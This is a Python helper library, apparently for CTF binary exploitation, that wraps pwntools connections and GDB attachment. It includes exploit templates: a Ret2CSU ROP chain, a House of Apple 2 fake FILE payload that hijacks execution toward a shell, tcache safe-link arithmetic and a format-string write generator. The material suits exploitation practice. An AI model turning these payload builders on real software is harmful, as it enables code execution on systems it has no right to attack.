# ruff: noqa: F401, F403, F405, E702
import builtins
import os
import socket
import struct
import subprocess
import sys
import time
from typing import Any, Callable, TypeAlias, overload

import importlib

from pwn import *

from Mypwn.SyscallManager import SyscallManager


# 尝试导入 pwncli 用于 IO_FILE 结构体
try:
    from pwncli import IO_FILE_plus_struct
except ImportError:
    IO_FILE_plus_struct = None



# ================= 环境检测 =================


_INIT_UNSET = object()

Unpacker: TypeAlias = Callable[[bytes], int]
Packer: TypeAlias = Callable[[int], bytes]
LogHexFunc: TypeAlias = Callable[[str, int], Any]
LogTextFunc: TypeAlias = Callable[[str], Any]
IoHandle: TypeAlias = tube
ShellFunc: TypeAlias = Callable[[], None]
PathLikeStr: TypeAlias = str | os.PathLike[str]
TargetSpec: TypeAlias = str | tuple[str, int] | list[Any]


def is_wsl():
    try:
        with open("/proc/version", "r") as f:
            data = f.read().lower()
        return "microsoft" in data or "wsl" in data
    except:
        return False


def _parse_target(target):
    host, port = None, None
    if target:
        if isinstance(target, (list, tuple)):
            host, port = target[0], int(target[1])
        elif isinstance(target, str):
            parts = target.split(":") if ":" in target else target.split()
            if len(parts) >= 2:
                host, port = parts[0], int(parts[1])
    return host, port


def _resolve_binary(binary):
    return binary if binary else (context.binary.path if context.binary else None)


def _resolve_loader(ld_path: PathLikeStr | None = None, libc_path: PathLikeStr | None = None) -> str | None:
    if ld_path:
        return os.path.realpath(os.fspath(ld_path))
    if not libc_path:
        return None

    libc_dir = os.path.dirname(os.path.realpath(os.fspath(libc_path)))
    loader_candidates = []
    for name in os.listdir(libc_dir):
        if ".so" not in name:
            continue
        if not (name.startswith("ld-linux") or name.startswith("ld-musl") or name.startswith("ld-")):
            continue

        path = os.path.join(libc_dir, name)
        if os.path.isfile(path):
            loader_candidates.append(path)

    if not loader_candidates:
        return None

    loader_candidates.sort(
        key=lambda path: (
            0 if os.path.basename(path).startswith("ld-linux") else 1,
            len(os.path.basename(path)),
            os.path.basename(path),
        )
    )
    return loader_candidates[0]


def _update_exported_state(**items):
    globals().update(items)
    package_mod = sys.modules.get("Mypwn")
    if package_mod is not None:
        for key, value in items.items():
            setattr(package_mod, key, value)


def _build_io_helpers(io):
    s = lambda data: io.send(data)
    sl = lambda data: io.sendline(data)
    sa = lambda delim, data: io.sendafter(delim, data)
    sla = lambda delim, data: io.sendlineafter(delim, data)
    rcv = lambda num=4096: io.recv(num)
    rcu = lambda delim, drop=False: io.recvuntil(delim, drop)
    shell = lambda: io.interactive()
    return {
        "io": io,
        "s": s,
        "sl": sl,
        "sa": sa,
        "sla": sla,
        "rcv": rcv,
        "rcu": rcu,
        "shell": shell,
    }


def _bind_io_helpers(target_globals, io):
    helpers = _build_io_helpers(io)
    target_globals.update(helpers)
    _update_exported_state(**helpers)
    return helpers["shell"]


def _resolve_ssl_options(
    IsSSL: bool = False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context: Any = None,
    ssl_args: dict[str, Any] | None = None,
) -> tuple[bool, str | bool | None, Any, dict[str, Any] | None]:
    if ssl is None:
        ssl = IsSSL
    return ssl, sni, ssl_context, ssl_args


def _open_io(
    target=None,
    binary=None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR=False,
    IsSSL=False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> IoHandle | None:
    host, port = _parse_target(target)
    if host and port:
        ssl, sni, ssl_context, ssl_args = _resolve_ssl_options(
            IsSSL=IsSSL,
            ssl=ssl,
            sni=sni,
            ssl_context=ssl_context,
            ssl_args=ssl_args,
        )
        log.success(f"\033[36miOpen: Remote ({host}:{port})\033[0m")
        return remote(
            host,
            port,
            ssl=ssl,
            sni=sni,
            ssl_context=ssl_context,
            ssl_args=ssl_args,
        )

    bin_file = _resolve_binary(binary)
    if not bin_file:
        log.error("iOpen Failed: No binary specified!")
        return None

    log.success(f"\033[36miOpen: Local ({bin_file})\033[0m")
    env = None
    loader_path = _resolve_loader(ld_path=ld_path, libc_path=libc_path)
    if libc_path and loader_path:
        libc_dir = os.path.dirname(os.path.realpath(os.fspath(libc_path)))
        log.info(f"iOpen: Using loader {loader_path}")
        return process(
            [loader_path, "--library-path", libc_dir, os.fspath(bin_file)],
            aslr=not NOASLR,
        )

    if libc_path:
        env = os.environ.copy()
        env["LD_PRELOAD"] = str(libc_path)
    return process(bin_file, aslr=not NOASLR, env=env)


def _GDB_FUNC(target_io=None, scripts=""):
    if target_io is None:
        caller_globals = sys._getframe(1).f_globals
        target_io = caller_globals.get("io")
        if target_io is None:
            package_mod = sys.modules.get("Mypwn")
            if package_mod is not None:
                target_io = getattr(package_mod, "io", None)

    if not isinstance(target_io, process):
        log.info("GDB: Skipping (Not a local process)")
        return

    base_script = scripts + "\nrename_import ./.rename\n"

    if is_wsl():
        # 改为 nt (new-tab) 独立弹窗
        context.terminal = [
            "wt.exe",
            "nt",
            "-d",
            ".",
            "wsl.exe",
            "-d",
            "Ubuntu-24.04",
            "bash",
            "-c",
        ]
    elif os.environ.get("TMUX"):
        context.terminal = ["tmux", "split-window", "-h"]

    gdb.attach(target_io, gdbscript=base_script)


# ================= 核心封装 iopen =================


@overload
def iopen(
    target: TargetSpec | None,
    binary: PathLikeStr,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR: bool = False,
    IsSSL: bool = False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> IoHandle: ...


@overload
def iopen(
    target: TargetSpec,
    binary=None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR: bool = False,
    IsSSL: bool = False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> IoHandle: ...


@overload
def iopen(
    target: None = None,
    binary: None = None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR: bool = False,
    IsSSL: bool = False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> None: ...


def iopen(
    target: TargetSpec | None = None,
    binary: PathLikeStr | None = None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR=False,
    IsSSL=False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> IoHandle | None:
    """
    手动建立连接，并自动注入快捷交互函数到全局。
    用法: io = iopen("127.0.0.1:9999"), iopen(target="host:443", ssl=True),
    或 io = iopen(binary="./pwn")
    """
    io = _open_io(
        target=target,
        binary=binary,
        libc_path=libc_path,
        ld_path=ld_path,
        NOASLR=NOASLR,
        IsSSL=IsSSL,
        ssl=ssl,
        sni=sni,
        ssl_context=ssl_context,
        ssl_args=ssl_args,
    )

    # 自动注入快捷函数
    if io:
        target_globals = sys._getframe(1).f_globals
        _bind_io_helpers(target_globals, io)

    return io


# ================= 初始化 Init =================


def init(
    binary_path=None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    debug=True,
    target=_INIT_UNSET,
    IsBomb=None,
    NOASLR=False,
    IsSSL=False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> tuple[IoHandle | None, ELF | None, ELF | None, Callable[..., None], ShellFunc | None] | None:
    """
    默认仅初始化环境，不建立连接。
    当传入 legacy 参数 `target=` / `IsBomb=` 时，兼容旧版行为：
    自动建立连接并返回 (io, elf, libc, GDB, shell)。
    """
    # 1. 设置 Log Level
    context.log_level = "debug" if debug else "info"

    # 2. 初始化 ELF 和 Libc
    elf = None
    libc = None
    if binary_path:
        binary_path = os.path.realpath(binary_path)
        elf = ELF(binary_path)
        context.binary = elf
    if libc_path:
        libc = ELF(libc_path)

    # 3. 自动加载系统调用号
    current_arch = elf.arch if elf else context.arch
    if current_arch:
        SyscallManager.load(current_arch)

    # 4. 注入到调用者全局
    target_globals = sys._getframe(1).f_globals
    target_globals.update(
        {
            "elf": elf,
            "libc": libc,
            "GDB": _GDB_FUNC,
        }
    )
    _update_exported_state(elf=elf, libc=libc, GDB=_GDB_FUNC)
    log.success("\033[32mEnvironment Initialized (Global: elf, libc, GDB)\033[0m")

    legacy_mode = target is not _INIT_UNSET or IsBomb is not None
    if not legacy_mode:
        return None

    io = _open_io(
        target=None if target is _INIT_UNSET else target,
        binary=binary_path,
        libc_path=libc_path,
        ld_path=ld_path,
        NOASLR=NOASLR,
        IsSSL=IsSSL,
        ssl=ssl,
        sni=sni,
        ssl_context=ssl_context,
        ssl_args=ssl_args,
    )
    shell = None
    if io:
        shell = _bind_io_helpers(target_globals, io)
    else:
        target_globals["io"] = None
        target_globals["shell"] = None
        _update_exported_state(io=None, shell=None)

    return io, elf, libc, _GDB_FUNC, shell


@staticmethod
def get_log_function() -> tuple[LogHexFunc, LogTextFunc, LogTextFunc, LogTextFunc]:
    return (
        lambda msg, hexVal: success(f"\033[33m{msg} -> {hex(hexVal)}\033[0m"),
        lambda msg: success(f"\033[33m{msg}\033[0m"),
        lambda msg: info(msg),
        lambda msg: debug(msg),
    )


@staticmethod
def get_loglevel_function() -> tuple[Callable[[], None], Callable[[], None]]:
    def setinfo():
        context.log_level = "info"

    def setdebug():
        context.log_level = "debug"

    return setinfo, setdebug


def get_static_wrappers(io):
    return (
        lambda data: io.send(data),
        lambda data: io.sendline(data),
        lambda delim, data: io.sendafter(delim, data),
        lambda delim, data: io.sendlineafter(delim, data),
        lambda num=4096, t=Timeout.default: io.recv(num, t),
        lambda delim, drop=False, t=Timeout.default: io.recvuntil(delim, drop, t),
    )


def get_dynamic_wrappers():
    return (
        lambda io, data: io.send(data),
        lambda io, data: io.sendline(data),
        lambda io, delim, data: io.sendafter(delim, data),
        lambda io, delim, data: io.sendlineafter(delim, data),
        lambda io, num=4096, t=Timeout.default: io.recv(num, t),
        lambda io, delim, drop=False, t=Timeout.default: io.recvuntil(delim, drop, t),
    )


def get_io_wrappers(io=None):
    """
    获取交互函数。
    - 如果传入 io: 返回绑定 io 的函数，用法: sla(delim, data)
    - 如果 io 为 None (IsBomb模式): 返回未绑定函数，用法: sla(io, delim, data)
    """
    if io:
        return get_static_wrappers(io)
    else:
        return get_dynamic_wrappers()


# ================= 工具 (Tool) =================


class Tool:
    @staticmethod
    def get_arch_packer(elf: ELF | None) -> tuple[Unpacker, Packer, int]:
        """返回 unpk, dopk, word_size"""
        if not elf:
            return (lambda x: 0), (lambda x: b""), 0
        if elf.arch == "i386":
            return (lambda x: u32(x.ljust(4, b"\x00"))), (lambda x: p32(x)), 4
        elif elf.arch == "amd64":
            return (lambda x: u64(x.ljust(8, b"\x00"))), (lambda x: p64(x)), 8
        return (lambda x: 0), (lambda x: b""), 0

    @staticmethod
    def get_byte_packer() -> tuple[Callable[[int], bytes], Callable[[bytes, int], int]]:
        """
        return
            int_to_byte: lambda function,
            byte_to_int: lambda function
        """
        return lambda int_val: str(int_val).encode(), lambda byte_val, k=16: int(
            byte_val.decode(), k
        )


# ================= 攻击板子 (Template) =================
class Template:
    @staticmethod
    def tcache_safelink(target_addr, tcache_addr):
        """计算 Tcache Key 异或保护"""
        return target_addr ^ (tcache_addr >> 12)

    @staticmethod
    def csu_gadget(csu_front, csu_end, call_target, rdi=0, rsi=0, rdx=0):
        """Ret2CSU 板子"""
        # csu_end: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
        # csu_front: mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12+rbx*8]
        payload = flat(
            [
                csu_end,
                0,
                1,
                call_target,
                rdx,
                rsi,
                rdi,
                csu_front,
                b"A" * 56,  # 填充
            ]
        )
        return payload

    @staticmethod
    def house_of_apple2(addr, _IO_wfile_jumps, RIP):
        """
        House of Apple 2 (All in One)
        addr: 伪造 FILE 结构体的起始地址 (通常在堆上)
        _IO_wfile_jumps: libc 中 _IO_wfile_jumps 的地址
        RIP: 想要劫持执行流的目标地址
        """
        if not IO_FILE_plus_struct:
            log.error("Need 'pwncli' installed for House of Apple!")
            return b""

        # 0xe0 是 wide_data 偏移, 再加 0xe0 是 wide_vtable 偏移
        wide_data_entry = addr + 0xE0
        wide_data_vtable_entry = addr + 0xE0 + 0xE0

        # 1. 构造 Main FILE
        fake_IO_FILE = IO_FILE_plus_struct()
        fake_IO_FILE.flags = u64(b" sh".ljust(8, b"\x00"))  # 配合 system 使用
        fake_IO_FILE._mode = 0
        fake_IO_FILE._IO_write_ptr = 1
        fake_IO_FILE._IO_write_base = 0
        fake_IO_FILE.vtable = _IO_wfile_jumps
        fake_IO_FILE._wide_data = wide_data_entry
        fake_IO_FILE._lock = wide_data_entry
        payload = bytes(fake_IO_FILE)

        # 2. 构造 Wide Data Vtable 指针
        pad = flat([b"\x00" * 0xE0, wide_data_vtable_entry])
        payload += pad

        # 3. 构造 Wide Vtable (劫持 doallocate)
        # _wide_data->_wide_vtable->doallocate (+0x68) = RIP
        payload += p64(RIP) * 0x10

        return payload


# ================= 格式化字符串助手 =================


class FmtStrHelper:
    def __init__(self, offset, arch="amd64", align_bytes=None):
        """
        offset: 格式化字符串偏移
        arch: 架构 ('amd64'/64 或 'i386'/32)
        align_bytes: (可选) 手动指定对齐长度。如果不指定，64位默认为16，32位默认为8
        """
        self.offset = offset

        # 1. 根据 arch 设置字长和打包函数
        if str(arch) == "64" or arch == "amd64":
            self.word_size = 8
            self.pack = p64
            self.default_align = 16
        elif str(arch) == "32" or arch == "i386":
            self.word_size = 4
            self.pack = p32
            self.default_align = 8
        else:
            raise ValueError(f"Unsupported Architecture: {arch}")

        self.align_size = align_bytes if align_bytes else self.default_align

    def write_byte(self, addr, value, key=None):
        """生成写入 1 个字节的 payload"""
        # %c%hhn 逻辑
        val_str = f"%{value}c" if value > 0 else ""

        # 2. 真正用到 arch 的地方：
        # 使用 self.align_size 进行对齐 (而不是写死 16)
        # 使用 self.pack(addr) 打包地址 (而不是依赖全局 context)
        fmt_part = f"{val_str}%{self.offset}$hhn".encode().ljust(self.align_size, b"A")
        addr_part = self.pack(addr)

        payload = fmt_part + addr_part

        # 处理 Key
        if key is not None:
            real_payload = xor(key, payload)
            new_key = payload + key[len(payload) :]
            return real_payload, new_key

        return payload

    def write_ptr(self, addr, value, key=None):
        """
        [智能写入指针]
        根据 arch 自动决定是写 8 字节 (Qword) 还是 4 字节 (Dword)。
        替代原来的 write_qword。
        """
        payloads = []
        curr_key = key

        # 3. 真正用到 arch 的地方：
        # 根据 word_size 循环 (64位循环8次，32位循环4次)
        for i in range(self.word_size):
            part = value & 0xFF
            value = value >> 8

            if curr_key is not None:
                p, curr_key = self.write_byte(addr + i, part, curr_key)
                payloads.append(p)
            else:
                p = self.write_byte(addr + i, part)
                payloads.append(p)

        if key is not None:
            return payloads, curr_key
        return payloads

    # 保留旧名称兼容，强制写8字节
    def write_qword(self, addr, value, key=None):
        return self._write_fixed_len(addr, value, 8, key)

    # 强制写4字节
    def write_dword(self, addr, value, key=None):
        return self._write_fixed_len(addr, value, 4, key)

    def _write_fixed_len(self, addr, value, length, key):
        payloads = []
        curr_key = key
        for i in range(length):
            part = value & 0xFF
            value = value >> 8
            if curr_key is not None:
                p, curr_key = self.write_byte(addr + i, part, curr_key)
                payloads.append(p)
            else:
                p = self.write_byte(addr + i, part)
                payloads.append(p)

        if key is not None:
            return payloads, curr_key
        return payloads



 
